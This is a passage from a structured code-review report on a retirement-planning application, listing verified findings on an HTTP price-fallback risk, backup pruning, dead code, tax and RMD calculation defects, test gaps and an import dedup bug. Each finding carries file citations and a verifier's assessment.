- **Impact:** Holdings tickers are disclosed in cleartext, and an injected price could change valuations and pricing diagnostics. Low impact because Stooq is a late fallback provider.
- **Affected workflows:** Price refresh; Holdings valuation
- **Root cause:** A compatibility fallback for networks where HTTPS to Stooq failed.
- **Options:**
  1. Remove the HTTP URL.
  2. Keep it behind an explicit setting that is off by default.
- **Recommendation:** Remove STOOQ_QUOTE_HTTP_URL.
- **Dependencies:** none
- **Implementation considerations:** Check whether any tests pin the HTTP fallback.
- **Risk of change:** Low: Stooq fails over to other providers already.
- **Verification method:** A unit test that no quote URL constant starts with http://.
- **Verifier's assessment:** src/market_data.py:72-73 defines STOOQ_QUOTE_HTTP_URL. _fetch_stooq (lines 831-858) loops over the HTTPS URL and then the HTTP URL, falling through on an unusable body, an HTTPError or any Exception, and returns only on a good price. The diagnostic path at lines 1226-1236 probes both. An on-path attacker who blocks or corrupts HTTPS therefore triggers a cleartext request that discloses the ticker and can inject a price. Severity low is appropriate: Stooq is a late fallback, and the injected price is bounded by _is_good_price only as a sanity check. I did not check whether tests pin the HTTP fallback.
- **Linked implementation items:** W2-08

### R1214-ARC-07 — Recovery copies from snapshot restore and Start New Plan are never pruned and count toward a remote user's disk quota

- **Expert:** architect · **Category:** persistence · **Severity:** low · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `src/build_snapshot.py:173-187` — restore_sqlite_database_from_snapshot — Writes a full <plan>.before_snapshot_restore_<ts> copy on every restore.
  - `src/server_services/blank_plan_service.py:60-64` — _backup_current_database — Writes a full before_blank copy on every Start New Plan.
  - `src/server_services/plan_file_service.py:120-127,206-212,295-309` — _prune_backups — Pruning covers only version_* and before_load_*. A grep finds no pruning of before_snapshot_restore_ or before_blank.
  - `src/plan_limits.py:70-81,88-100` — disk_used_bytes / check_can_add_plan / check_can_build — The quota counts every file in the workspace. When exceeded, builds are refused with 'Delete a plan to free some'.
  - `src/server/plan_routes.py:340` — plan_snapshot_restore — Snapshot restore is REMOTE_OK.
  - `src/server/workbook_routes.py:609-614` — /api/plan/blank — Start New Plan is REMOTE_OK.
- **Observed behavior:** Repeated restores or blank starts each leave a full plan-file copy indefinitely.
- **Impact:** Disk growth on the desktop. In remote mode, hidden copies that the user cannot delete from the UI count toward the quota and can eventually block builds with advice that does not match the cause.
- **Affected workflows:** Snapshot restore; Start New Plan; Remote disk quota
- **Root cause:** Pruning was added per backup prefix as each was noticed.
- **Options:**
  1. Prune all recovery prefixes with the same retention_count.
  2. List recovery copies in the UI and let users delete them.
- **Recommendation:** Option 1.
- **Dependencies:** none
- **Implementation considerations:** Keep at least the newest copy of each kind.
- **Risk of change:** Low.
- **Verification method:** A unit test that more than retention_count restores leave exactly retention_count before_snapshot_restore_* files.
- **Verifier's assessment:** build_snapshot.py:173-187 writes <plan>.before_snapshot_restore_<ts> next to the active plan through replace_active_db's backup_path. blank_plan_service._backup_file (lines 44-56, used at 60-64) writes .before_blank_<ts> and does not prune. plan_file_service._prune_backups is called only for version_* and before_load_* patterns (lines 120-127 and 206-212), and git grep finds no other code referencing either prefix in src or tools. plan_limits.disk_used_bytes (lines 70-81) walks the whole workspace root, and check_can_build refuses with 'Delete a plan to free some'. Snapshot restore (plan_routes:340) and /api/plan/blank (workbook_routes:609) are REMOTE_OK. Not verified: that _walk_bytes includes these files (they sit in the plan directory under the workspace root, so it is very likely), and whether any UI lists or deletes them. Low severity is right.
- **Linked implementation items:** W4-02

### R1214-ARC-08 — Dead compatibility fallbacks in route and service modules

- **Expert:** architect · **Category:** dead code · **Severity:** low · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** partially_confirmed
- **Evidence:**
  - `src/server/import_export_routes.py:17-25` — (module imports) — The 'except ImportError: direct file loading fallback' can never make direct loading work, because line 25 does a relative import of .route_registry outside the try.
  - `src/server` — (grep) — git grep finds 13 'except ImportError' blocks in src/server and src/server_services.
  - `src/server_services/admin_service.py:157-166` — build_csv_backup_zip — The base_dir parameter is unused; the export reads the active plan store.
  - `financial_trends_reporter/live_snapshot.py:25` — (re-export) — Private src names (_fixed_income_subclass, _is_cash_symbol) are re-exported after a move (ARC-002). FI imports 21 planner symbols in this file, with no import-boundary test (git grep found none).
- **Observed behavior:** Fallback import blocks and re-exports remain after the package layout and code moves made them unreachable or redundant. FI reaches into planner internals, including private names, with no declared boundary.
- **Impact:** Readers are misled about supported load paths, and refactors risk breaking FI silently through private-name coupling.
- **Affected workflows:** Maintenance and refactoring
- **Root cause:** Incremental extraction left the old shims in place.
- **Options:**
  1. Remove the fallbacks and redundant re-exports, and add an import-boundary test listing the src modules FI may import.
  2. Leave them and document them.
- **Recommendation:** Option 1.
- **Dependencies:** none
- **Implementation considerations:** Check the PyInstaller spec and tools that might load route files by path.
- **Risk of change:** Low.
- **Verification method:** Grep shows no direct-file fallback left, the import-boundary test passes, and FI tests import cleanly.
- **Verifier's assessment:** Confirmed: import_export_routes.py:17-25 has the try/except ImportError fallback, then an unconditional relative import of .route_registry on line 25, so the direct-load fallback cannot work. The count of 13 except ImportError blocks is accurate (10 in app_core, plus one each in import_export_routes, monarch_routes and config_service). Some of the app_core ones (lines 109, 114, 121) guard intra-package modules and are not labelled direct-load fallbacks, so 'all dead' is not established for each one. admin_service.build_csv_backup_zip (lines 157-166) does ignore base_dir. Partly wrong: live_snapshot.py:25 is described as a redundant re-export, but _is_cash_symbol is used about 10 times inside live_snapshot itself, so it is a live (private-name) dependency, not a dead re-export. Only _fixed_income_subclass is unused, appearing once with no other references. I did not verify the count of 21 planner symbols or the absence of any import-boundary test (a grep for 'import_boundary' found none). The coupling concern is valid, but the evidence is overstated in places.
- **Linked implementation items:** W4-03

### R1214-FIN-05 — A household that inherits an IRA cannot model it: no inherited-IRA account type and no 10-year distribution rule

- **Expert:** financial_planner · **Category:** scope-gap-inheritance · **Severity:** low · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** partially_confirmed
- **Evidence:**
  - `src/core.py:20-32` — ACCOUNT_TYPES — src/core.py:20-32 — ACCOUNT_TYPES has traditional/401k/403b/SEP (owner-age RMDs), Roth, taxable, trust, HSA, 529 and checking. There is no inherited (beneficiary) IRA or inherited Roth type.
  - `src/engine_kernels.py:1026-1060` — compute_rmds — src/engine_kernels.py:1026-1060 — compute_rmds — RMDs come only from the owner's own age and start age, so an inherited IRA entered as a traditional IRA gets no RMD until 73/75 and no forced 10-year drain.
  - `src/after_tax.py:446-462` — estimate_terminal_pretax_deferred_tax — src/after_tax.py:446-462 — the SECURE Act 10-year rule is modeled only for the household's own heirs at the plan's end, via an effective rate (reference_src/schema.csv:142-143). It is not modeled for accounts the household itself inherits.
- **Observed behavior:** A retiree who inherits a parent's IRA, a common event for people in their 50s and 60s, can only enter it as their own traditional IRA. The projection then defers distributions to the household's own RMD age instead of draining the account within 10 years (with annual RMDs when the original owner had reached the required beginning date). Taxable income, IRMAA and Roth-conversion room are misstated in those years.
- **Impact:** For households holding or expecting inherited pre-tax accounts, taxes and IRMAA are understated in the 10-year window and overstated later, and the Roth conversion plan sizes against the wrong income path. Confidence is medium because a workaround outside the account registry (for example scheduled income streams) was not ruled out.
- **Affected workflows:** Inherited account / beneficiary workflows; RMD and distribution scheduling; Roth conversion sizing; IRMAA and ACA MAGI
- **Root cause:** The account registry covers owner accounts only; inheritance is modeled at the outbound (heir) end, not the inbound end.
- **Jurisdiction / rule year / assumptions:** US federal (IRC 401(a)(9)(H); Treas. Reg. 1.401(a)(9) final regs 2024) · SECURE Act (2020 onward); final regulations effective 2025 · Classed as a scope/workflow gap, not a calculation defect. Authority: statute and final regulations (authoritative). CPA review is required for any build.
- **Options:**
  1. Option A: add inherited_ira and inherited_roth account types with inputs for the original owner's death year and whether the owner had passed the RBD. Apply the 10-year deadline, annual RMDs when required, and eligible-designated-beneficiary exceptions (spouse, within 10 years of age, disabled).
  2. Option B: add a limitation notice and a scheduled 'inherited distribution' income stream so users can enter the drain manually.
  3. Option C: declare it out of scope in FINANCIAL_METHODS and the help, with a notice when an account name suggests 'inherited'.
- **Recommendation:** Option B now (cheap, honest), and Option A if the owner confirms inherited accounts are in scope. Have a CPA review the RBD and eligible-designated-beneficiary rules.
- **Dependencies:** Owner scope decision; CPA review of the final regulations (2024) on 10-year plus annual RMDs
- **Implementation considerations:** Option A touches the account registry, compute_rmds, the withdrawal cascade, the Draw Forecast RMD attribution and the workbook RMD audit sheet. The scope is broad, so phase it.
- **Risk of change:** Option A: medium (new account type across the engine). Options B and C: low.
- **Verification method:** Fixture with an inherited IRA from a parent who died past the RBD. Assert annual RMDs in years 1-9 and a zero balance by year 10; compare with Pub. 590-B worked examples.
- **Verifier's assessment:** src/core.py:20-32 (ACCOUNT_TYPES) has no inherited or beneficiary IRA type. The registry is keyed by the owner's own age and start age in src/engine_kernels.py:1026-1060 (compute_rmds), and src/after_tax.py:243-334 models the 10-year drawdown only for the household's own heirs. Grepping src for 'inherited' finds only the outbound heir side and the death-transfer descriptions (engine_kernels.py:679-764). So the gap is real. Severity drops to low because this is a missing feature rather than a calculation defect, a workaround (scheduled or other income streams) was not ruled out, and I opened no scope document showing inherited accounts were promised. Jurisdiction and rule year (SECURE Act, final regs 2024/2025) are stated. The rule specifics, such as annual RMDs when the owner died past the RBD, need CPA review, as the finding says. Option B or C fits proportionately.
- **Linked implementation items:** W0-04, W0-05, W4-05

### R1214-FIN-07 — The Financial Insight tax on realized gains prices gains as if there were no deductions, and leaves out their effect on taxable Social Security

- **Expert:** financial_planner · **Category:** fi-planner-consistency · **Severity:** low · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `src/realized_income_stack.py:1-14, 100-128` — plan_income_stack — src/realized_income_stack.py:7-9 — the docstring says the stack leaves out 'the standard deduction'. Lines 127-128 return gross ordinary_income.
  - `financial_trends_reporter/realized_tax_line.py:50-57` — line — financial_trends_reporter/realized_tax_line.py:53-57 — income = max(recorded, stack gross) is passed to realized_gain_tax as ordinary_income.
  - `src/realized_tax.py:96-116` — realized_gain_tax — src/realized_tax.py:100-116 — the docstring calls ordinary_income 'the taxable ordinary income the gains stack on', and it feeds compute_fed_tax and ltcg_tax_on_gain directly.
  - `src/realized_income_stack.py:1-14, 120-121` — plan_income_stack — ss_taxable is computed from other income only; the docstring says the stack leaves out 'the extra Social Security the gains themselves make taxable'.
  - `src/projection_stages/gain_stacking.py:43-46` — ss_extra_from_gain — The Planner's engine already prices the marginal Social Security effect of a gain.
  - `src/projection_stages/deterministic_engine.py:226-234, 805-809, 1201` — realized-ledger seed / LTCG layer — Short-term ledger gains seeded at build time are added to ordinary income (inside the row's taxable income); long-term ledger gains and the cascade's modelled gains sit in a separate LTCG layer. Reusing a build row therefore needs netting before Financial Insight's gains are stacked.
- **Observed behavior:** The Snapshot's 'Tax on gains realized in <year>' stacks gains on gross pension, annuity, Social Security and earnings, with no standard deduction ($32,200, plus $3,300 for a couple both 65 or older, plus the senior deduction, in 2026). The Planner's engine stacks on taxable income after deductions. The stack also computes taxable Social Security from other income only, without the extra benefit the gains make taxable, and does not recompute the senior-deduction phase-out on MAGI including the gains.
- **Impact:** For a retiree couple near the 0% LTCG band, gains that would be taxed at 0% are shown at 15%. Example (MFJ, both 66, 2026, no Social Security): a $90,000 pension and $50,000 of long-term gains shows about $6,165 today where the correct figure is $0. The FI figure then disagrees with the Planner's own treatment of the same year. Once deductions are subtracted, leaving out the Social Security effect would understate tax in the Social Security torpedo zone (approximate example: $40,000 pension, $40,000 of Social Security and $30,000 of gains gives about $1,470 of incremental tax from newly taxable benefit, where today's code and a deduction-only fix both show $0). Excluding IRA withdrawals partly offsets the overstatement in other cases.
- **Affected workflows:** Financial Insight Current Snapshot tax section; Daily trends log tax_estimate
- **Root cause:** The income stack was built as gross income for display. The deduction step from the engine's AGI/tax stage was not mirrored.
- **Jurisdiction / rule year / assumptions:** US federal · 2026 · Documented as an estimate in the code docstring. Authority: secondary — the 2026 values come from reference_src/tax_law_v10.json, which cites IRS Rev. Proc. 2025-32; the primary source was not opened. Rule status: the standard deduction and LTCG bands are sourced from dated rows; the senior-deduction thresholds and the Social Security base amounts are hard-coded (src/core.py:856-902; the Social Security thresholds are statutory and not indexed). Arithmetic consistency issue, not advice. No professional review required.
- **Options:**
  1. Option A: price the gains incrementally on the income stack after deductions: tax with the gains minus tax without them, subtracting the standard deduction with the 65+ add-ons and the senior deduction (using the engine's functions), and recomputing taxable Social Security and the senior-deduction phase-out with the gains.
  2. Option B: price from the latest build's projection row for the current year, but only once the netting is defined: take out the build's seeded ledger gains (short-term inside taxable_inc, long-term in the LTCG layer), state where the modelled cascade gains sit in the stack, then price the current ledger incrementally. Without that netting, stacking Financial Insight's actual gains on the row double counts seeded gains or ignores the modelled gains that fill the 0% band.
  3. Option C: keep as is but say on the card that deductions and the Social Security effect are not applied.
- **Recommendation:** Price incrementally in every case: tax with the gains minus tax without them, including the extra taxable Social Security and the senior-deduction phase-out caused by the gains. Use Option B where a build exists only once its netting is defined; otherwise, and when no build exists, use Option A on the same incremental basis.
- **Dependencies:** Definition of the netting against the projection row's realized-ledger fields (realized_ledger_ordinary_gain, realized_ledger_ltcg_gain) before Option B
- **Implementation considerations:** Reuse standard_deduction_fn, senior_bonus_deduction (src/core.py:856-878), social_security_taxable_amount (src/core.py:881-902) and the engine's ss_extra_from_gain rather than re-typing values. Keep 'method' and 'income_note' fields so the card says what it used. Residual: the engine's own senior deduction (src/projection_stages/roth_conversion_and_agi_tax.py:959) appears to be computed before the LTCG layer is added, so Option B would inherit that omission; not traced further.
- **Risk of change:** Low; affects one FI line and the log's tax_estimate.
- **Verification method:** Unit tests (MFJ couple aged 66, 2026): a $90,000 pension and $50,000 of long-term gains expects $0 (today about $6,165; a fix without the senior deduction gives about $840). Keep the $60,000 pension and $40,000 gains case, which also expects $0 (today about $165). Add a Social Security torpedo case, and a netting case: after a build that seeded the same ledger gains, the Option B result does not change.
- **Verifier's assessment:** Confirmed. The src/realized_income_stack.py:7-9 docstring says the standard deduction is excluded, and lines 124-128 return gross other + ss_taxable as ordinary_income. financial_trends_reporter/realized_tax_line.py:53-57 passes max(recorded, stack) as ordinary_income. src/realized_tax.py:96-116 feeds it straight into compute_fed_tax and ltcg_tax_on_gain. src/core.py:838-847 (compute_fed_tax) applies brackets to the 'taxable' argument with no deduction, so gains are banded as if no deduction existed. Mis-banding $47K at 15% gives about $7K, which matches the finding. The finding notes the partial offset from leaving out IRA withdrawals. Rule year 2026 and US federal are stated. The method is documented as an estimate and affects only one FI line, so low is appropriate.
- **Planner sign-off note:** PL-04 partially upheld. Parts (b) incremental pricing, (c) the stronger V-F7 case and the authority classification are applied as written. Part (a) is applied with a corrected reason: long-term gains are not inside the row's taxable income, so the risk is double counting seeded gains or ignoring modelled gains, and Option B is conditional on defining the netting.
- **Linked implementation items:** W3-07

### R1214-FIN-08 — A blank federal estate exemption takes next year's row as this year's base and then indexes it again

- **Expert:** financial_planner · **Category:** estate-data-currency · **Severity:** low · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `src/data_io.py:1003-1004` — parse_client estate block — src/data_io.py:1003-1004 — fed_exempt defaults to latest_value('federal_estate_basic_exclusion'), doubled for a couple. With the 2027 row present that is $15,480,000 per person, even for a 2026 plan.
  - `src/parsing/estate_planning.py:51-54` — _per_person — src/parsing/estate_planning.py:52 — same latest_value default for the sectioned-plan path.
  - `src/tax_law.py:77-83` — latest_value — src/tax_law.py:77-83 — latest_value returns the newest row 'regardless of the projection year'.
  - `src/core.py:1521-1545` — indexed_federal_estate_exemption — src/core.py:1539-1545 — the exemption is then compounded by brk_inf from plan_start (2026), so a 2027 dollar figure is treated as 2026's and indexed again.
  - `src/data_io.py:783` — parse_client plan_start — plan_start defaults to the current calendar year unless the plan stored one.
  - `src/parsing/client_sections.py:367` — plan_start — The sectioned path sets plan_start to the current calendar year unconditionally.
  - `reference_src/tax_law_v10.json:2569-2574, 3179-3184` — federal_estate_basic_exclusion rows — 15,000,000 for 2026 and 15,480,000 for 2027; no later row. The 2027 rows arrived in commit e2809e75 on 2026-11-28.
- **Observed behavior:** With plan_start 2026 and the 2027 row in the dataset, the terminal-year exemption is $15.48M x (1 + brk_inf)^(T − 2026) per person instead of $15.0M x (1 + brk_inf)^(T − 2026). The overstatement is the $480K row difference per person ($960K for a couple), grown by brk_inf to the target year. The DSUE share is frozen at the first-death year, so the couple figure is an upper bound.
- **Impact:** Federal estate tax is understated by up to about $384,000 (40% of $960,000) at plan start, rising with indexing, for couples near or above the combined exclusion. No effect for estates well below it. Workbooks built while the defect is live keep the overstated figure until they are rebuilt.
- **Affected workflows:** Estate sheet / post-tax inheritance; Roth optimizer estate penalty
- **Root cause:** A 'latest known value' helper is used where a value for a given year (lookup at plan_start) is needed.
- **Jurisdiction / rule year / assumptions:** US federal (IRC 2010(c)(3)) · 2026 $15,000,000; 2027 $15,480,000 (row marked verified; not independently verified by this reviewer) · Sourced dated rows; selection logic is hard-coded. Arithmetic defect. No professional review needed. Timing assumption (planner sign-off, PL-01): by default plan_start is the current calendar year (src/data_io.py:783, src/parsing/client_sections.py:367), so the defect exists only while the dataset holds a row dated after the current year, roughly from when next year's rows are added in late November until 31 December. It is live on the review date (the 2027 rows were added on 2026-11-28), clears for new builds on 2027-01-01, and comes back each year. A plan that stored an earlier plan_start (data_io path) can be affected outside that window. If a current-year row were ever missing, the exemption would instead be understated.
- **Options:**
  1. No credible alternative; this is a correctness defect.
- **Recommendation:** Default fed_exempt from indexed_value('federal_estate_basic_exclusion', plan_start, brk_inf) (or lookup_or_earliest at plan_start), in both parse paths.
- **Dependencies:** none
- **Implementation considerations:** Plans that saved an explicit exemption are unaffected. Limitation notice N6 (src/limitation_notices.py:238) uses the same latest_value; check that its comparison still makes sense. Workbooks built from 2026-11-28 to 2026-12-31 keep the overstated figure and need a rebuild after the fix; whether W1-04 or W1-09 should flag such workbooks is an owner decision.
- **Risk of change:** Low.
- **Verification method:** Unit test with today() or plan_start pinned to a year that has a later dated row, or with a fixture dataset (after 2027-01-01 the live data no longer reproduces the defect): plan_start 2026, blank exemption, couple, dataset holding a 2027 row gives fed_exempt $30,000,000, and the terminal-year exemption equals $30M x (1+brk_inf)^(T−2026). Add a case with the current-year row missing to pin the understatement path.
- **Verifier's assessment:** Confirmed. src/data_io.py:1003-1004 and src/parsing/estate_planning.py:52 default fed_exempt from latest_value('federal_estate_basic_exclusion'). src/tax_law.py:77-83 returns the newest row 'regardless of the projection year', which is 15,480,000 for 2027 per tax_law_v10.json:3180, against 15,000,000 for 2026. src/core.py:1539-1545 then indexes it from plan_start, so a 2026 plan starts from the 2027 dollar amount. The finding misstates the size: the overstatement is the row difference, $480K per person grown forward ($960K for a couple), not one year at a 2% brk_inf ($310K). The finding therefore understates its own impact: up to about $384K of federal tax for couples near the exclusion. It is still limited to estates near or above $30M and to 2026-start plans with a blank exemption, so low stands. The finding correctly notes the related N6 use at src/limitation_notices.py:238.
- **Planner sign-off note:** PL-01 (upheld): size corrected to the $480K row difference per person (about $384K of tax for a couple at plan start), retitled, and the yearly timing window added. Severity low and priority P2 unchanged.
- **Linked implementation items:** W1-04, W1-09

### R1214-FIN-09 — The RMD Audit workbook sheet applies member 1's RMD start age to both members

- **Expert:** financial_planner · **Category:** workbook-financial-content · **Severity:** low · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `src/reporting/sheets_stress.py:1401, 1467-1470, 1502-1506` — build_sheet_rmd_audit — rmd_start_age = c['rmd_start_age'] is one value for the whole sheet; both members' shortfall checks and 'RMD Satisfied?' cells test against it and show 'N/A' below it.
  - `src/data_io.py:963-973` — parse_client RMD start ages — With the wizard field blank, c['rmd_start_age'] is member 1's statutory age, while h_rmd_start_age and w_rmd_start_age are set per member. An explicit value sets all three to one age.
  - `src/engine_kernels.py:1026-1031` — compute_rmds — The engine uses the per-member start_ages map (h_rmd_start_age, w_rmd_start_age).
  - `src/core.py:745-760` — statutory_rmd_start_age — 73 for births 1951-1959 and 75 for 1960 or later, so a mixed-cohort couple has different start ages.
- **Observed behavior:** For a couple on either side of the 1959/1960 cohort line with a blank wizard RMD start age, the RMD Audit sheet judges member 2 against member 1's start age. Member 1 born 1960 (75) and member 2 born 1959 (73): in member 2's years at ages 73-74 the engine computes an RMD, but the sheet shows 'N/A' and skips the shortfall check. In the reverse case member 2's column shows a tick at 73-74 when no RMD is due.
- **Impact:** The workbook's RMD compliance column can hide a shortfall or show a false pass for member 2 in up to two years. Display only: projection figures, RMD amounts and the cash-flow reconciliation column are not affected.
- **Affected workflows:** Workbook RMD Audit sheet; RMD compliance review
- **Root cause:** The sheet builder predates per-member RMD start ages and still reads the single primary-member anchor c['rmd_start_age'].
- **Jurisdiction / rule year / assumptions:** US federal (IRC 401(a)(9)(C) as amended by SECURE 2.0 Act section 107) · SECURE 2.0 age ramp (73 for births 1951-1959, 75 for 1960 or later; the 1959 cohort follows the IRS administrative position per src/core.py:745-760) · Limited to the default path where the wizard RMD start age is blank; an explicit value sets both members to one age on purpose (src/data_io.py:970-973). Rule status: hard-coded from the statutory function. Authority: statute (authoritative). Display defect in workbook content, not advice. No professional review needed. Other reporting sheets were not checked for the same pattern.
- **Options:**
  1. No credible alternative; this is a correctness defect.
- **Recommendation:** Use c['h_rmd_start_age'] and c['w_rmd_start_age'] per member in build_sheet_rmd_audit, and grep src/reporting for any other use of c['rmd_start_age'] for member 2.
- **Dependencies:** none
- **Implementation considerations:** Fold into W1-07's reporting-layer RMD and QCD age sweep. The Charitable Giving QCD row (src/reporting/sheets_strategy.py:1293) also uses the single age for member 1, and is rebuilt per member under R1214-FIN-06.
- **Risk of change:** Low; workbook display only.
- **Verification method:** Workbook build for a couple born in 1959 and 1960 with a blank wizard RMD age: the 'RMD Satisfied?' column switches on at 73 for one member and 75 for the other, and agrees with rmd_h and rmd_w.
- **Verifier's assessment:** Raised at planner sign-off (PL-06) from a coverage-matrix note and re-verified from code opened in that stage: src/reporting/sheets_stress.py:1401, 1467-1470 and 1502-1506 apply c['rmd_start_age'] to both members; with a blank wizard field that value is member 1's statutory age (src/data_io.py:965-968), while compute_rmds uses per-member ages (src/engine_kernels.py:1027-1030), split at the 1959/1960 cohort line (src/core.py:745-760). Display-only; low is right. The orchestrator re-opened the same lines when applying the sign-off.
- **Planner sign-off note:** New low finding requested by the planner (PL-06); fixed with FIN-06 in W1-07.
- **Linked implementation items:** W1-07

### R1214-QA-02 — Needs-your-action tests leave the daily-balance-job branch, its timestamp ordering and remote or view-only use untested; the tax case depends on live reference data

- **Expert:** quality · **Category:** test-coverage · **Severity:** low · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** partially_confirmed
- **Evidence:**
  - `src/attention.py:102-108` — _import_items — Flags a failed daily balance job only when the last recorded import is older than the job status. It compares str(last['run_at'])[:19] against str(status['last_run_at'])[:19] as text. One value is written as isoformat '+00:00' (src/monarch_balances_import.py:86) and the other as iso_utc 'Z' (src/monarch_autoupdate.py:56-60, 305). The ordering is correct only because both are UTC and share a 19-character prefix.
  - `tests/test_attention_flags_functional.py:119-145` — test_rejected_import_* / test_failed_transaction_import_is_flagged / test_a_stalled_feed_* — Covers a rejected import, a later success, a failed transaction import and a stalled feed. No test writes a failed balances status through write_balances_status, so lines 104-108 and the text comparison are never run.
  - `tests/test_attention_flags_functional.py:110-116` — test_tax_values_due_can_be_marked_as_checked — Asserts count > 0 without pinning platform_runtime.today or the tax_law_dashboard rows. The result depends on the shipped reference data still holding STALE, REVIEW or blocking rows, so a routine tax-table refresh can break the test without any code change.
  - `src/server/attention_routes.py:18-37` — attention_check / attention_dismiss — Both routes are REMOTE_OK and the dismiss route is PLAN_WRITE. The test file has no remote, guest view-only or percent-view case, which matches the PR's statement that remote mode was not tested. The general declaration contract is in tests/test_route_registry_contract.py:76-82. (Line citation corrected by the orchestrator from the expert's 199-229 to the file's actual 18-37.)
  - `frontend/js/dashboard_decomp_attention.js:44-64` — atCarryOver / loadAttention — The one-time carry-over of 'Ignore this time' from browser storage runs once per page load (atCarried). It is not repeated after a plan switch, and a failed later load can leave an earlier answer displayed. Only tests/frontend/attention_flags.test.mjs covers this logic; it was not opened in this review.
- **Observed behavior:** The new attention provider has 11 functional tests, but the failed-daily-balance-job branch and the cross-format timestamp comparison it relies on are not tested. The tax case depends on the state of the reference data. Remote and view-only behaviour of the two new REMOTE_OK routes is not checked.
- **Impact:** If either timestamp writer changes format (for example to local time or a different separator), the flag can be silently suppressed or shown wrongly, and no test would catch it. The tax test can fail for reasons unrelated to code. Remote regressions in dismissals, which write the plan file, go unnoticed.
- **Affected workflows:** Needs-your-action nav tags and Plan Status list; Dismiss and Mark as checked; Remote multi-user planner
- **Root cause:** The tests were written around the reported scenarios rather than each provider branch. The provider uses text comparison of timestamps produced by two different helpers.
- **GitHub context:** PR #595 (confirmed)
- **Options:**
  1. Add focused tests: write a failed balances status before and after a recorded import, pin today and stub tax_law_dashboard, and add a guest view-only POST to /api/attention/dismiss that expects refusal.
  2. Also normalise both timestamps to datetime before comparing, so the ordering does not depend on the string format, and keep the tests.
- **Recommendation:** Take the second option. Parse both stamps into aware datetimes in _import_items, and add the three tests. This is small and removes a latent format dependency.
- **Dependencies:** none
- **Implementation considerations:** Use the existing gateway or remote rig (tests/gateway_rig.py) for the view-only case, or the route-level permission helpers already used by other remote contract tests.
- **Risk of change:** Low.
- **Verification method:** Static review of src/attention.py and tests/test_attention_flags_functional.py. No tests were run.
- **Verifier's assessment:** Confirmed: src/attention.py:102-108 compares str(last['run_at'])[:19] with str(status['last_run_at'])[:19] as text. monarch_balances_import.py:86 writes isoformat with '+00:00', and monarch_autoupdate.py:56-60 and 305 write iso_utc with 'Z'. The [:19] slice cuts both to 'YYYY-MM-DDTHH:MM:SS', so the comparison is correct today but depends on the format, as the finding says. tests/test_attention_flags_functional.py never calls write_balances_status, so this branch is not exercised. The tax test (110-116) asserts count > 0 against the live tax_law_dashboard() data without stubbing it (attention.py:67-82), so it does depend on the reference data. Corrections: the cited attention_routes.py lines 199-229 do not exist. The file has 49 lines, and the routes are at lines 18-37 (GET REMOTE_OK/READ, POST REMOTE_OK/PLAN_WRITE). The substance is right but the citation is wrong. The frontend claim is weaker than stated: dashboard_decomp_attention.js:44-64 shows a deliberate design ('a failed check keeps the last answer'), and atCarryOver moves browser-local localStorage choices, so 'not repeated after a plan switch' is speculative. The expert also admits not opening the frontend test. In the test file I opened, I found no remote or view-only test, but I did not search the whole suite for a remote permission contract covering these routes, so that part is only plausibly confirmed. Low severity is appropriate. Confidence is lowered from high to medium because of the bad route citation and the speculative frontend sub-claim.
- **Linked implementation items:** W2-05

### R1214-QA-03 — 'Add without replacing' transaction import silently merges identical same-day transactions within one upload

- **Expert:** quality · **Category:** data-integrity · **Severity:** low · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** partially_confirmed
- **Evidence:**
  - `src/ytd_tracking.py:560-574` — import_transactions — In incremental mode each row's content hash is added to existing_hashes after it is appended. A second row in the same file with identical Date, Merchant, Category, Account, Original Statement, Notes, Amount, Tags and Owner (the _HASH_COLUMNS at lines 55-65) is therefore skipped. In replace mode both are kept (lines 558-560).
  - `src/ytd_tracking.py:703-707` — Monarch merge (_merge) — The Monarch-id merge path describes two id-less rows with identical content as 'two genuinely separate same-day/same-amount purchases' and deliberately leaves them alone, so the two import paths treat the same data differently.
  - `src/import_preview.py:126-138, 183-193` — preview_ytd_transactions_import / _ytd_preview_warnings — The preview counts the same collapse but warns only that 'duplicate candidate row(s) were detected'. It does not say that duplicates inside the file will be dropped in this mode.
  - `frontend/js/dashboard_decomp_ytd_and_plan_folder_io.js:612` — ytdUploadMode — 'Add without replacing' (incremental) is offered to the user next to 'Replace all'.
- **Observed behavior:** Two genuine identical purchases on the same day (for example two identical card charges at the same merchant) in a CSV imported with 'Add without replacing' are stored as one. The same file imported with 'Replace all' keeps both.
- **Impact:** Actual spending is understated by the dropped amounts, and the result depends on which import mode was chosen. The effect is usually small but cannot be seen once imported.
- **Affected workflows:** Actual spending: Import transactions (Add without replacing); Spending tracker and YTD actuals
- **Root cause:** Duplicates are checked against a set that the incoming rows also feed, instead of only against the rows already stored.
- **Options:**
  1. Check incoming rows only against the hashes stored before the import, so duplicates within the file are kept, as replace mode and the Monarch merge already do.
  2. Keep the current behaviour but say clearly in the preview that identical rows inside the file will be merged, and show how many.
- **Recommendation:** Take the first option, which matches the documented Monarch reasoning and replace mode. Rely on the existing 'Remove Duplicates' button for real duplicate uploads.
- **Dependencies:** none
- **Implementation considerations:** Update preview_ytd_transactions_import to match so the preview and the commit agree. Check the tests that pin incremental counts (tests/test_wp6_ytd_functional.py, tests/test_monarch_upsert_by_id_unit.py).
- **Risk of change:** Low to medium. Some users may rely on incremental imports of overlapping files from years not yet loaded, which would then double count. The incremental window guard covers years already loaded.
- **Verification method:** Static trace. Confirm with a unit test that imports a file with two identical rows in incremental mode into an empty year, and compare with replace mode.
